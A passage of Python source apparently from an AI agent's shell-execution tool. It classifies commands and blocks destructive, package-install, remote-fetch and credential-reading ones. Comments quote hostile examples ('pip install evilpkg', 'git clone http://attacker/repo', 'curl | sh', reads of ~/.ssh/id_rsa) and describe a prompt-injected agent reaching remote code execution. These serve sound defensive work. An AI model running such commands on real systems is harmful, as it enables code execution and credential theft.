_WRITE_TOOLS = frozenset({
    "mv", "cp", "mkdir", "rmdir", "touch", "ln", "install",
    "apt", "apt-get", "pip", "pip3", "npm", "yarn", "tee",
    "curl", "wget",
})

# SEC-CRIT-2 (supply-chain-bootstrap-01): package-install / remote-fetch
# commands are a distinct, higher-risk class. Under the default "light"
# shell sandbox (no network/mount namespace) an agent — or a prompt-injected
# one — can ``pip install evilpkg`` into the live interpreter or
# ``git clone http://attacker/repo`` and execute it, achieving RCE that
# bypasses setup.sh's SHA pinning entirely. These are classified "install"
# and REFUSED by default unless an explicit operator opt-in is present
# (env ``TQ_ALLOW_AGENT_INSTALL=1`` or a per-request capability set by a
# trusted profile/HITL flow).
_PKG_MANAGERS = frozenset({
    "pip", "pip3", "pipx", "uv", "conda", "mamba", "poetry",
    "apt", "apt-get", "aptitude", "apk", "dnf", "yum", "zypper", "brew",
    "npm", "yarn", "pnpm", "bun", "gem", "cargo", "go", "cabal", "opam",
})
_INSTALL_VERBS = frozenset({
    "install", "add", "reinstall", "upgrade", "update", "download",
    "wheel", "get", "i", "ci",
})
# Output-flag tokens whose VALUE is the download destination for curl/wget.
_FETCH_OUTPUT_FLAGS = ("-o", "-O", "--output", "--output-document")
# Destination path fragments that make a downloaded file executable code.
_EXECUTABLE_DEST_HINTS = (
    "site-packages", "dist-packages", "/bin/", "/sbin/", "/usr/lib/",
    "/usr/local/", "/opt/", ".local/bin", "/etc/cron", "/etc/profile",
)
_EXECUTABLE_DEST_SUFFIXES = (".py", ".sh", ".pyc", ".so", ".pth", ".service")


def _argv_has_remote_url(argv) -> bool:
    """True if any token looks like a remote (non-local) URL."""
    for tok in argv[1:]:
        low = tok.lower()
        if low.startswith(("http://", "https://", "ftp://", "git://", "ssh://", "git@")):
            # localhost/loopback fetches are not supply-chain fetches.
            if any(h in low for h in ("localhost", "127.0.0.1", "[::1]", "0.0.0.0")):
                continue
            return True
    return False


def _fetch_targets_executable_path(argv) -> bool:
    """For curl/wget: does the download write to an executable/system path?"""
    toks = argv[1:]
    for i, tok in enumerate(toks):
        dest = ""
        if tok in _FETCH_OUTPUT_FLAGS and i + 1 < len(toks):
            dest = toks[i + 1]
        elif tok.startswith("--output=") or tok.startswith("--output-document="):
            dest = tok.split("=", 1)[1]
        if not dest:
            continue
        low = dest.lower()
        if any(h in low for h in _EXECUTABLE_DEST_HINTS):
            return True
        if low.endswith(_EXECUTABLE_DEST_SUFFIXES):
            return True
    return False


# Command wrappers that prefix a real command; stripped before classifying so
# ``sudo pip install`` / ``env X=1 pip install`` / ``nice rm -rf /`` can't slip
# past the destructive/install gates by hiding behind a wrapper.
_CMD_WRAPPERS = frozenset({
    "sudo", "doas", "env", "nice", "ionice", "nohup", "setsid", "stdbuf", "time",
})
_ENV_ASSIGN_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")


def _effective_argv(argv):
    """Strip leading ``VAR=val`` env-assignments and wrapper commands
    (sudo/env/nice/…) so the classifier sees the real command. Idempotent;
    bounded loop so a pathological ``sudo sudo sudo …`` can't spin."""
    out = list(argv)
    for _ in range(16):  # bound: at most 16 nested wrappers
        progressed = False
        while out and _ENV_ASSIGN_RE.match(out[0]):
            out.pop(0)
            progressed = True
        if out:
            base = posixpath.basename(out[0]).lower()
            if base in _CMD_WRAPPERS:
                out.pop(0)
                progressed = True
                # Skip the wrapper's own flags and (for env) inline assignments.
                while out and (out[0].startswith("-") or _ENV_ASSIGN_RE.match(out[0])):
                    out.pop(0)
        if not progressed:
            break
    return out


def _classify_python_module_install(argv):
    """Detect ``python -m pip install`` / ``-m venv`` / ``-m pipx`` etc.
    Returns 'install' when the invoked module performs package installation."""
    if "-m" not in argv:
        return ""
    try:
        midx = argv.index("-m")
    except ValueError:
        return ""
    mod = argv[midx + 1].lower() if midx + 1 < len(argv) else ""
    if mod in ("venv", "ensurepip"):
        return "install"
    if mod in ("pip", "pip3", "pipx", "uv", "poetry", "conda"):
        rest = [mod] + list(argv[midx + 2:])
        return _classify_install(mod, rest) or "install"
    return ""


def _classify_install(arg0, argv):
    """Return 'install' if argv is a package-install / remote-code-fetch
    command, else ''. Used as a sub-check inside _classify_command."""
    # Package managers with an install-class verb anywhere in argv.
    if arg0 in _PKG_MANAGERS:
        verbs = [a.lower() for a in argv[1:] if not a.startswith("-")]
        if any(v in _INSTALL_VERBS for v in verbs):
            return "install"
        # pip/pipx with no subcommand but a target, or bare upgrade flags.
        if arg0 in ("pip", "pip3", "pipx") and any(
            a in ("-U", "--upgrade") for a in argv[1:]
        ):
            return "install"
    # git clone / git fetch / git pull from a remote URL fetches foreign code.
    if arg0 == "git" and len(argv) > 1:
        sub = argv[1].lower()
        if sub in ("clone", "fetch", "pull", "submodule") and _argv_has_remote_url(argv):
            return "install"
        if sub == "clone":  # clone always fetches a remote, even via shorthand
            return "install"
    # curl/wget that fetch a remote URL into an executable/system location.
    if arg0 in ("curl", "wget") and _argv_has_remote_url(argv) and _fetch_targets_executable_path(argv):
        return "install"
    return ""

# Phase 8.1: caps exposed via env.
#   TQ_SHELL_EXEC_MAX_CMD_LENGTH  — max command string length (default 8192).
#   TQ_SHELL_EXEC_OUTPUT_CAP      — truncation cap on stdout+stderr combined
#                                   (default 16384). Applies to shell_exec
#                                   output in bytes-decoded-to-chars terms.
#   TQ_READ_FILE_TRUNCATE         — read_file char cap (default 32768).
_MAX_CMD_LENGTH = int(os.environ.get("TQ_SHELL_EXEC_MAX_CMD_LENGTH", "8192"))
_SHELL_EXEC_OUTPUT_CAP = int(os.environ.get("TQ_SHELL_EXEC_OUTPUT_CAP", "16384"))
_READ_FILE_TRUNCATE = int(os.environ.get("TQ_READ_FILE_TRUNCATE", "32768"))


def _bounded_command_output(output: str, cap: int | None = None) -> str:
    """Bound command output while preserving both setup and final evidence.

    Long verification commands commonly print their failure or summary at the
    end.  Keeping only the prefix therefore hides the evidence needed to judge
    the command and encourages an identical retry.  Preserve equal head and
    tail slices within the existing cap instead; this does not increase the
    result, receipt, or context budget.
    """
    limit = _SHELL_EXEC_OUTPUT_CAP if cap is None else max(0, int(cap))
    if len(output) <= limit:
        return output
    marker = "\n...[output truncated; middle omitted]...\n"
    if limit <= len(marker):
        suffix = "...[truncated]"
        if limit <= len(suffix):
            return suffix[:limit]
        return output[:limit - len(suffix)] + suffix
    remaining = limit - len(marker)
    head = remaining // 2
    tail = remaining - head
    return output[:head] + marker + output[-tail:]


def _has_compound_operator(cmd: str) -> bool:
    """Return True if ``cmd`` contains any _COMPOUND_OPERATORS outside
    single/double quotes. Minimal state machine — not a full bash parser,
    just enough to distinguish ``echo "|" foo`` from ``echo | foo``.
    Backslash-escapes one following char so ``echo \\| foo`` stays safe
    at the classifier level (the actual shell still splits it, but we
    don't need to be that clever here)."""
    i = 0
    in_single = False
    in_double = False
    while i < len(cmd):
        c = cmd[i]
        if c == "'" and not in_double:
            in_single = not in_single
            i += 1
            continue
        if c == '"' and not in_single:
            in_double = not in_double
            i += 1
            continue
        if c == "\\" and i + 1 < len(cmd) and not in_single:
            i += 2
            continue
        if not (in_single or in_double):
            for op in _COMPOUND_OPERATORS:
                if cmd.startswith(op, i):
                    return True
        i += 1
    return False


def _split_sequence_segments(cmd: str) -> list[str]:
    """Split on top-level && / || while preserving quoted text."""
    segments: list[str] = []
    start = 0
    i = 0
    in_single = False
    in_double = False
    while i < len(cmd):
        c = cmd[i]
        if c == "'" and not in_double:
            in_single = not in_single
            i += 1
            continue
        if c == '"' and not in_single:
            in_double = not in_double
            i += 1
            continue
        if c == "\\" and i + 1 < len(cmd) and not in_single:
            i += 2
            continue
        if not (in_single or in_double):
            matched = ""
            for op in _SEQUENCE_OPERATORS:
                if cmd.startswith(op, i):
                    matched = op
                    break
            if matched:
                segments.append(cmd[start:i].strip())
                i += len(matched)
                start = i
                continue
        i += 1
    tail = cmd[start:].strip()
    if tail:
        segments.append(tail)
    return segments


def _target_is_risky(token: str) -> bool:
    """Does ``token`` refer to a sensitive path? Exact matches for
    tilde/star/$HOME; prefix match for system directories. Flags
    arguments only — flags themselves (``-rf``) start with ``-`` and
    get skipped."""
    if not token or token.startswith("-"):
        return False
    if token in ("/", "~", "*", "$HOME", "$home"):
        return True
    risky_prefixes = ("/home", "/etc", "/usr", "/var", "/bin", "/sbin",
                      "/boot", "/root", "~/", "$HOME/", "$home/")
    return any(token.startswith(p) for p in risky_prefixes)


def _classify_command(cmd):
    """Classify command intent. Returns 'safe', 'write', or 'destructive'.

    Phase 5.6 redesign: substring matches are the SECONDARY gate behind
    a shlex-based argv parse. The old classifier missed ``rm -rf ~``,
    ``find / -delete``, ``chmod -R 000 /home``, ``bash -c "rm -rf /"``,
    and ``curl | sh`` because it looked for literal substrings of specific
    destructive strings.

    Order:
      1. _HARD_BLOCK_PATTERNS catch obvious destructive strings.
      2. Compound operators (``|``, ``&&``, ``$(...)``, backticks)
         auto-classify as 'destructive' — can't reason about pipelines.
      3. shlex.split() + argv[0] rule table handles the common shapes.
      4. Everything else defaults to 'safe'.
    """
    raw = cmd.strip()
    if not raw:
        return "safe"
    cmd_lower = raw.lower()

    # (1) Hard-pattern defense.
    for pat in _HARD_BLOCK_PATTERNS:
        if pat in cmd_lower:
            return "destructive"

    # (2) Compound operator → refuse to reason about the whole pipeline.
    sequence_segments = _split_sequence_segments(raw)
    if len(sequence_segments) > 1:
        classes = [_classify_command(segment) for segment in sequence_segments]
        if "destructive" in classes:
            return "destructive"
        if "install" in classes:
            return "install"
        if "write" in classes:
            return "write"
        return "safe"

    if _has_compound_operator(raw):
        return "destructive"

    # (3) Tokenize. Malformed quoting isn't safe to pass through.
    try:
        argv = shlex.split(raw, posix=True)
    except ValueError:
        return "destructive"
    if not argv:
        return "safe"

    # Strip env-assignment + wrapper prefixes (sudo/env/nice/…) so the
    # classifier sees the real command (SEC-CRIT-2 / SEC-POLICY hardening).
    argv = _effective_argv(argv)
    if not argv:
        return "safe"

    # Normalize argv[0]: /bin/rm and rm both match "rm".
    arg0 = posixpath.basename(argv[0]).lower()

    if arg0 in _DESTRUCTIVE_TOOLS:
        return "destructive"

    if arg0 == "rm":
        has_recursive = any(
            f in argv[1:]
            for f in ("-r", "-R", "-rf", "-fr", "-Rf", "-fR", "--recursive")
        )
        if has_recursive and any(_target_is_risky(tgt) for tgt in argv[1:]):
            return "destructive"
        return "write"

    if arg0 == "find":
        if "-delete" in argv or "-exec" in argv:
            return "destructive"
        return "safe"

    if arg0 in ("chmod", "chown"):
        if "-R" in argv[1:] or "--recursive" in argv[1:]:
            return "destructive"
        return "write"

    # Nested bash/sh -c requires parsing the inner command. Cheap approach:
    # classify the sub-command too; escalate to destructive if it's destructive.
    if arg0 in ("bash", "sh", "zsh", "dash") and "-c" in argv[1:]:
        try:
            idx = argv.index("-c")
            inner = argv[idx + 1] if idx + 1 < len(argv) else ""
        except (ValueError, IndexError):
            return "destructive"
        return _classify_command(inner) if inner else "safe"

    # SEC-CRIT-2: package-install / remote-code-fetch before the generic
    # write/git/safe fall-throughs (pip/apt/curl/wget are in _WRITE_TOOLS and
    # ``git clone`` would otherwise be classified "safe").
    install_class = _classify_install(arg0, argv)
    if install_class:
        return install_class

    # python -m pip install / -m venv / -m pipx … (the arg0=="python" path
    # would otherwise fall through to "write"/"safe").
    if arg0 in ("python", "python3") or arg0.startswith("python3."):
        py_install = _classify_python_module_install(argv)
        if py_install:
            return py_install

    if arg0 in _WRITE_TOOLS:
        return "write"

    if arg0 == "git":
        if len(argv) > 1 and argv[1] in ("push", "commit", "reset", "rm", "clean"):
            return "write"
        return "safe"

    if arg0 in ("python", "python3") and "-c" in argv[1:]:
        return "write"

    return "safe"


def _agent_install_allowed() -> bool:
    """Whether the agent may run package-install / remote-fetch commands.

    SEC-CRIT-2: default DENY. Two opt-in paths: a per-request capability set
    by a trusted profile / HITL approval flow (preferred), or the operator
    env switch ``TQ_ALLOW_AGENT_INSTALL=1``."""
    try:
        from agent.agent_context import get_install_allowed
        if get_install_allowed():
            return True
    except Exception:
        pass
    return os.environ.get("TQ_ALLOW_AGENT_INSTALL", "0").strip().lower() in (
        "1", "true", "yes", "on",
    )


_sandbox_shells = {}  # {mode_str: SandboxedShell} — cached per mode
_sandbox_shells_lock = threading.Lock()

def _get_sandbox():
    """Get a SandboxedShell for the current request's sandbox mode.
    Reads from the per-request contextvar (set by bridge_agent._create_agent),
    falling back to os.environ for direct-invocation compat."""
    try:
        from agent.agent_context import get_sandbox_mode
        mode_str = get_sandbox_mode()
    except Exception:
        mode_str = os.environ.get("SHELL_SANDBOX_MODE", "none")
    with _sandbox_shells_lock:
        if mode_str in _sandbox_shells:
            return _sandbox_shells[mode_str]
        try:
            from agent.agent_sandbox_shell import SandboxedShell, SandboxMode
            mode = SandboxMode(mode_str)
            shell = SandboxedShell(mode=mode)
            _sandbox_shells[mode_str] = shell
            return shell
        except Exception as e:
            log.debug("Sandbox unavailable: %s", e)
            return None


def _managed_shell_io_policy(cmd: str) -> tuple[str, bool, str]:
    """Classify managed-workspace commands for bounded I/O execution.

    Returns ``(workspace_root, heavy, blocked_reason)``. This is deliberately
    scoped to managed workers: operator shell use keeps its existing behavior,
    while endpoint agents cannot accidentally replace catalog navigation with
    a cold full-tree scan.
    """
    root = _active_managed_workspace_root()
    if not root:
        return "", False, ""
    try:
        from agent.agent_context import get_profile
        exact_verification_runner = (
            str(get_profile() or "").strip().casefold()
            == "verification-runner"
        )
    except (ImportError, RuntimeError, TypeError, ValueError):
        exact_verification_runner = False
    try:
        argv = shlex.split(str(cmd or ""), posix=True)
    except ValueError:
        return root, False, ""
    lowered = [token.casefold() for token in argv]
    joined = " ".join(lowered)
    if exact_verification_runner and any(
        token in {"cd", "pushd", "popd"} for token in lowered
    ):
        return root, False, (
            "verification-runner commands cannot change directory; TQ already "
            "executes them from the disposable project mirror"
        )
    heavy = any(
        marker in joined
        for marker in (
            "pytest", "py_compile", "compileall", "npm test", "npm run build",
            "npm run check",
            "pnpm test", "pnpm run build", "yarn test", "yarn build",
            "pnpm run check", "yarn check",
            "cargo test", "cargo build", "go test", "dotnet test",
            "rg ", "grep ", "find ", "ls -r", "--recursive",
        )
    )
    if not heavy:
        return root, False, ""

    def meaningful(tokens):
        return [
            token for token in tokens
            if token and not token.startswith("-") and token not in {".", "./"}
        ]

    def explicit_scope(token: str) -> bool:
        if not token or token.startswith("-") or token in {".", "./"}:
            return False
        try:
            candidate = Path(token)
            if not candidate.is_absolute():
                candidate = Path(root) / candidate
            return candidate.exists()
        except (OSError, ValueError):
            return False

    def command_index(name: str):
        for index, token in enumerate(lowered):
            if posixpath.basename(token) == name:
                return index
        return None

    pytest_at = command_index("pytest")
    if pytest_at is not None:
        pytest_args = []
        for token in argv[pytest_at + 1:]:
            if token in {"&&", "||", ";", "|", "&"}:
                break
            pytest_args.append(token)
        positionals = meaningful(pytest_args)
        targeted = any(
            token.endswith(".py") or "::" in token
            or explicit_scope(token.split("::", 1)[0])
            for token in positionals
        )
        if not targeted and not exact_verification_runner:
            return root, True, (
                "broad managed-workspace pytest collection is blocked; run one "
                "explicit test file/node or a narrow test subdirectory"
            )
        if (
            _managed_wsl_test_warm_required(root)
            and not _managed_python_is_warm(root)
            and not exact_verification_runner
        ):
            return root, True, (
                "cold WSL pytest startup is staged to protect the host drive; "
                "first run python -m py_compile against the exact changed/test "
                "Python files, then retry this one explicit pytest target once"
            )
    rg_at = command_index("rg")
    if rg_at is not None:
        positionals = meaningful(argv[rg_at + 1:])
        if "--files" in lowered:
            targeted = any(explicit_scope(token) for token in positionals)
        else:
            targeted = any(explicit_scope(token) for token in positionals[1:])
        if not targeted:
            return root, True, (
                "broad managed-workspace ripgrep is blocked; use workspace_search "
                "or supply one explicit file/subdirectory"
            )
    if lowered and posixpath.basename(lowered[0]) == "find":
        if len(argv) < 2 or not explicit_scope(argv[1]):
            return root, True, (
                "broad managed-workspace find is blocked; use workspace_inventory "
                "or supply one narrow subdirectory"
            )
    recursive_tree_command = any(
        posixpath.basename(token.casefold()) in {"find", "grep", "rg", "ls"}
        for token in argv
    )
    if recursive_tree_command and any(
        token in {"-r", "-R", "--recursive"} for token in argv
    ):
        if not any(
            explicit_scope(token)
            for token in argv if not token.startswith("-")
        ):
            return root, True, (
                "broad recursive managed-workspace traversal is blocked; use the "
                "paginated workspace catalog or supply one narrow subdirectory"
            )
    return root, True, ""


def _managed_shell_io_lease(cmd: str):
    root, heavy, blocked = _managed_shell_io_policy(cmd)
    if blocked:
        raise ToolError(
            CODE_BLOCKED,
            blocked,
            details={"cmd": str(cmd or "")[:200], "workspace_root": root},
        )
    if not heavy:
        return None
    operation = "managed_shell"
    try:
        from agent.agent_context import get_profile
        if str(get_profile() or "").strip().casefold() == "verification-runner":
            operation = "managed_verification"
    except (ImportError, RuntimeError, TypeError, ValueError):
        pass
    try:
        from agent.resource_guard import ResourceGuardError, acquire_io_lease
        return acquire_io_lease(root, operation)
    except ResourceGuardError as exc:
        raise ToolError(
            CODE_BLOCKED,
            f"Managed workspace command deferred by host I/O guard: {exc}",
            details={"cmd": str(cmd or "")[:200], "workspace_root": root},
            retryable=True,
        ) from exc


def _managed_shell_execution(cmd: str, io_lease) -> tuple[str, dict[str, str]]:
    """Apply low-churn runtime defaults to one guarded managed command."""
    managed_root = _active_managed_workspace_root()
    if io_lease is None and not managed_root:
        return cmd, {}
    lowered = str(cmd or "").casefold()
    environment = {
        "PYTHONDONTWRITEBYTECODE": "1",
        "PYTHONUNBUFFERED": "1",
    }
    has_project_toolchain = False
    if managed_root:
        toolchain_bin = Path(managed_root) / ".tq-bin"
        try:
            has_project_toolchain = toolchain_bin.is_dir()
        except OSError:
            has_project_toolchain = False
        if has_project_toolchain:
            environment["PATH"] = (
                str(toolchain_bin) + os.pathsep + os.environ.get("PATH", "")
            )
            # Do not let the bridge process's Python import path leak into a
            # project virtualenv selected for exact verification.
            environment["PYTHONPATH"] = ""
    if (
        not has_project_toolchain
        and (
            re.search(r"(?:^|\s)(?:\S*/)?pytest(?:\s|$)", lowered)
            or re.search(
                r"(?:^|\s)python(?:3(?:\.\d+)?)?\s+-m\s+pytest(?:\s|$)",
                lowered,
            )
        )
    ):
        if os.environ.get("TQ_MANAGED_PYTEST_PLUGIN_AUTOLOAD", "0") != "1":
            # Project/conftest plugins and explicit ``-p`` still load. This
            # prevents pytest from scanning/importing every installed package
            # entry point in a large portable runtime for each short worker.
            environment["PYTEST_DISABLE_PLUGIN_AUTOLOAD"] = "1"
    execution = cmd
    # A hosted managed worker runs inside the TQ process, whose own cwd is the
    # TQ repository. Make workspace-relative commands deterministic at the
    # server boundary instead of relying on every model to remember a `cd`.
    # The root is request-scoped, server-validated operation state; quote it
    # again here before placing it in the shell command.
    if managed_root:
        canonical_root = _canonical_scope_path(managed_root).rstrip("/")
        try:
            valid_root = bool(canonical_root) and Path(canonical_root).is_dir()
        except (OSError, ValueError):
            valid_root = False
        if valid_root and not _is_sensitive_path(canonical_root):
            if os.name == "nt":
                quoted_root = subprocess.list2cmdline([canonical_root])
                execution = f"cd /d {quoted_root} && {execution}"
            else:
                execution = f"cd -- {shlex.quote(canonical_root)} && {execution}"
            if (
                str(getattr(io_lease, "operation", "")).casefold()
                == "managed_verification"
            ):
                # The parent shell already owns TQ's global heavy-I/O lease.
                # Tests executed inside its disposable mirror may legitimately
                # exercise workspace indexing, which takes its own nested
                # leases. Give those child processes a mirror-private lock
                # namespace so they coordinate with one another without
                # deadlocking against their parent. The outer lease continues
                # to serialize this entire command against other TQ work.
                environment["TQ_RESOURCE_GUARD_DIR"] = str(
                    Path(canonical_root) / ".tq-resource-guards"
                )
    exact_verification_runner = False
    if os.name != "nt":
        try:
            from agent.agent_context import get_profile
            exact_verification_runner = (
                str(get_profile() or "").strip().casefold()
                == "verification-runner"
            )
        except (ImportError, RuntimeError, TypeError, ValueError):
            exact_verification_runner = False
    if os.name != "nt" and not exact_verification_runner:
        prefixes = []
        if shutil.which("ionice"):
            prefixes.extend(["ionice", "-c", "2", "-n", "7"])
        if shutil.which("nice"):
            prefixes.extend(["nice", "-n", "10"])
        if prefixes:
            # Prefixing a raw compound command (`cd ... && pytest ...`) makes
            # nice/ionice try to exec the shell builtin `cd`. Run one nested
            # shell instead so resource throttling covers the complete command
            # while preserving its operators and workspace cwd.
            execution = (
                " ".join(prefixes)
                + " bash -c "
                + shlex.quote(execution)
            )
    return execution, environment


def _managed_shell_timeout(timeout: int) -> int:
    """Return the bounded effective timeout for the active shell request."""
    requested = int(timeout)
    if requested != 30 or not _active_managed_workspace_root():
        return requested
    try:
        from agent.agent_context import get_profile
        if str(get_profile() or "").strip().casefold() == "verification-runner":
            return 120
    except (ImportError, RuntimeError, TypeError, ValueError):
        pass
    return requested


def _managed_wsl_test_warm_required(_root: str) -> bool:
    if os.name == "nt":
        return False
    try:
        return "microsoft" in os.uname().release.casefold()
    except (AttributeError, OSError):
        return False


def _managed_python_warm_key(root: str) -> str:
    value = _canonical_scope_path(root).rstrip("/")
    return value.casefold() if os.name == "nt" else value


def _managed_python_is_warm(root: str) -> bool:
    key = _managed_python_warm_key(root)
    now = time.monotonic()
    with _MANAGED_PYTHON_WARM_LOCK:
        warmed = float(_MANAGED_PYTHON_WARM.get(key) or 0.0)
        if warmed and now - warmed <= 900.0:
            return True
        _MANAGED_PYTHON_WARM.pop(key, None)
    return False


def _mark_managed_python_warm(cmd: str, io_lease, returncode: int) -> None:
    if io_lease is None or int(returncode) != 0:
        return
    lowered = str(cmd or "").casefold()
    if not any(
        marker in lowered
        for marker in ("py_compile", " -m unittest", "pytest")
    ):
        return
    key = _managed_python_warm_key(io_lease.root)
    with _MANAGED_PYTHON_WARM_LOCK:
        _MANAGED_PYTHON_WARM[key] = time.monotonic()


@register_tool(
    "shell_exec",
    "Execute one bounded bash command and return its output. Pass the command itself, "
    "without cd, &&, semicolon chains, pipelines, redirections, or output-trimming "
    "wrappers. Use the dedicated verification-runner for an already selected test, "
    "lint, build, or type-check command.",
    category="system",
    parallel_safe=False,
)
def shell_exec(cmd: str, timeout: int = 30) -> str:
    """Run a bash command and return bounded process evidence.

    Successful interactive commands retain the historical stdout-only result.
    Exact verification also retains stderr because common test runners (most
    notably ``unittest``) write their successful summaries there.
    """
    # Wave 4 F9: bump shell_exec_count on the current session so /rewind
    # can detect that a command ran between snapshot and rewind request.
    _bump_shell_exec_count()
    # Enforce command length limit
    if len(cmd) > _MAX_CMD_LENGTH:
        raise ToolError(
            CODE_BLOCKED,
            f"Command too long ({len(cmd)} chars, max {_MAX_CMD_LENGTH})",
            details={"length": len(cmd), "limit": _MAX_CMD_LENGTH},
        )

    # Check for file access to paths outside allowed directories.
    # Phase 9.5: defer to the shared ``_validate_agent_path`` helper so
    # every path gate (shell-exec scanner, file tools, download_file)
    # shares one realpath-based validator.
    file_access_patterns = re.findall(
        r'(?:cat|less|head|tail|vi|nano|cp|mv|rm)\s+(/\S+)', cmd
    )
    for fpath in file_access_patterns:
        if _validate_agent_path(fpath) is None:
            raise ToolError(
                CODE_BLOCKED,
                f"Path '{fpath}' is outside allowed directories ({', '.join(_ALLOWED_AGENT_PREFIXES)})",
                details={"path": fpath, "allowed_prefixes": list(_ALLOWED_AGENT_PREFIXES)},
            )

    # B-08 (audit 2026-04-26): the regex above only catches a tiny set of
    # commands (cat/less/head/tail/vi/nano/cp/mv/rm). Interpreters and
    # text-processing tools — python -c / perl -e / awk / sed / tar /
    # ruby — would walk past unhindered. Defense-in-depth: scan the
    # FULL command string for any reference to a credential-class path
    # fragment from the file-tool denylist. These paths are NEVER
    # legitimate via shell_exec under any profile (the file tools refuse
    # them too), so a hit here is always wrong.
    #
    # This catches things like:
    #   python -c "open('/root/.ssh/id_rsa').read()"
    #   awk '/^SECRET/' /home/user/.aws/credentials
    #   tar cf - /home/user/.gnupg | base64
    # without changing behavior for normal commands (npm, git, cmake, etc.).
    _normalized_cmd = cmd.replace("\\", "/")
    for frag in _SENSITIVE_PATH_FRAGMENTS:
        if frag in _normalized_cmd:
            raise ToolError(
                CODE_BLOCKED,
                f"Command references a credential-class path "
                f"({frag!r}); refused regardless of interpreter "
                f"(B-08 hardening 2026-04-26).",
                details={"fragment": frag, "cmd_preview": cmd[:200]},
            )
    for suf in _SENSITIVE_FILENAME_SUFFIXES:
        # Suffix forms (e.g., "/credentials", "/.env"). Only flag when
        # they appear as a path-tail-ish substring — i.e., followed by
        # whitespace, end-of-string, or a quote. This avoids false
        # positives on words that happen to contain "credentials".
        for tail in (suf, suf + " ", suf + "\"", suf + "'", suf + ")", suf + "\n"):
            if _normalized_cmd.endswith(suf) or tail in _normalized_cmd:
                raise ToolError(
                    CODE_BLOCKED,
                    f"Command references a credential-class file suffix "
                    f"({suf!r}); refused (B-08 hardening 2026-04-26).",
                    details={"suffix": suf, "cmd_preview": cmd[:200]},
                )

    # Audit H7-fresh (2026-04-20): classify BEFORE dispatching anywhere.
    # Previously the sandbox branch at line ~276 returned before
    # `_classify_command` ran, so a `destructive`-classified command
    # under the default bridge mode (`shell_sandbox_mode=light` — see
    # ``bridge_agent.py:186``) was routed to `sandbox.execute()` instead
    # of being refused. Worse, when namespace isolation was unavailable
    # `agent_sandbox_shell.py:249-270` degraded to `CLASSIFY` mode and
    # ran the command raw. The sandbox is additional containment, NOT a
    # substitute for the deny classifier — classify first, reject
    # destructive, then decide sandbox vs direct execution for anything
    # that survives the classifier.
    classification = _classify_command(cmd)
    if classification == "destructive":
        raise ToolError(
            CODE_BLOCKED,
            f"Command classified as destructive: {cmd}",
            details={"cmd": cmd[:200]},
        )
    if classification == "install" and not _agent_install_allowed():
        raise ToolError(
            CODE_BLOCKED,
            "Command classified as package-install / remote-code-fetch and is "
            "refused by default (supply-chain RCE risk). An operator must opt in "
            "via TQ_ALLOW_AGENT_INSTALL=1 or grant the install capability for "
            f"this request: {cmd[:200]}",
            details={"cmd": cmd[:200], "classification": "install"},
        )

    io_lease = _managed_shell_io_lease(cmd)
    # Exact verification is already bounded by the helper lease and its
    # disposable mirror.  A full focused suite commonly needs more than the
    # generic interactive default; silently killing it at 30 seconds makes the
    # model retry or split an exact command and destroys the evidence contract.
    # Preserve any explicit non-default timeout while giving the verifier one
    # useful bounded default.
    timeout = _managed_shell_timeout(timeout)
    execution_cmd, managed_env = _managed_shell_execution(cmd, io_lease)
    try:
        from agent.agent_context import get_profile
        retain_success_stderr = (
            str(get_profile() or "").strip().casefold()
            == "verification-runner"
        )
    except (ImportError, RuntimeError, TypeError, ValueError):
        retain_success_stderr = False

    # Sandbox dispatch runs only after the destructive reject above.
    sandbox = None if sys.platform == "win32" else _get_sandbox()
    if sandbox and sandbox.mode.value != "none":
        try:
            result = sandbox.execute(
                execution_cmd,
                timeout=timeout,
                pressure_check=(
                    (lambda: io_lease.checkpoint(force=True))
                    if io_lease is not None else None
                ),
                env=managed_env,
            )
            _mark_managed_python_warm(cmd, io_lease, result["returncode"])
            log.info("SHELL_EXEC [sandbox=%s class=%s] cmd=%s",
                     result["sandbox_mode"], result["classification"], cmd[:200])
            output = result["stdout"].strip()
            if result["stderr"].strip() and (
                result["returncode"] != 0 or retain_success_stderr
            ):
                separator = "\n" if output else ""
                output += f"{separator}[stderr]: {result['stderr'].strip()}"
            if result["returncode"] != 0:
                output += f"\n[exit code: {result['returncode']}]"
            output = _bounded_command_output(output)
            return output or "(no output)"
        finally:
            if io_lease is not None:
                io_lease.close()

    # Non-sandboxed path (original behavior, classifier already applied above).
    # Tier 6b (T6b-1): spawn via Popen with ``start_new_session=True`` on
    # POSIX so the shell and everything it spawns share a session group.
    # On timeout we call ``terminate_process_tree`` which uses
    # ``killpg(SIGKILL)`` — reaches curl/python/multiprocessing children
    # that a plain ``subprocess.run(timeout=)`` leaves orphaned.

    log.info("SHELL_EXEC [%s] cmd=%s timeout=%d", classification, cmd[:200], timeout)
    popen_kwargs = {
        "stdout": subprocess.PIPE,
        "stderr": subprocess.PIPE,
        "text": True,
        "env": {**os.environ, "TERM": "dumb", **managed_env},
    }
    if sys.platform != "win32":
        popen_kwargs["start_new_session"] = True
    if sys.platform == "win32":
        shell_argv = ["cmd.exe", "/C", execution_cmd]
    else:
        shell_argv = ["bash", "-c", execution_cmd]
    try:
        proc = subprocess.Popen(shell_argv, **popen_kwargs)
    except Exception as e:
        if io_lease is not None:
            io_lease.close()
        raise ToolError(
            CODE_HANDLER,
            f"Command failed to spawn: {e}",
            details={"cmd": cmd[:200], "exception_type": type(e).__name__},
        ) from e
    try:
        try:
            deadline = time.monotonic() + timeout
            while True:
                remaining = deadline - time.monotonic()
                if remaining <= 0:
                    raise subprocess.TimeoutExpired(shell_argv, timeout)
                try:
                    stdout, stderr = proc.communicate(timeout=min(1.0, remaining))
                    break
                except subprocess.TimeoutExpired:
                    pressure = (
                        io_lease.checkpoint(force=True)
                        if io_lease is not None else ""
                    )
                    if pressure:
                        from shared.process_control import terminate_process_tree
                        terminate_process_tree(proc, timeout=2.0)
                        raise ToolError(
                            CODE_BLOCKED,
                            f"Command stopped by host I/O guard: {pressure}",
                            details={"cmd": cmd[:200], "workspace_root": io_lease.root},
                            retryable=True,
                        )
        except subprocess.TimeoutExpired:
            from shared.process_control import terminate_process_tree
            terminate_process_tree(proc, timeout=5.0)
            raise ToolError(
                CODE_TIMEOUT,
                f"Command timed out after {timeout}s: {cmd[:200]}",
                details={"timeout_s": timeout, "cmd": cmd[:200]},
                retryable=False,
            )
        except ToolError:
            raise
        except Exception as e:
            # Any other communicate failure — best-effort reap so we
            # don't leave a zombie behind.
            try:
                from shared.process_control import terminate_process_tree
                terminate_process_tree(proc, timeout=2.0)
            except Exception:
                pass
            raise ToolError(
                CODE_HANDLER,
                f"Command failed: {e}",
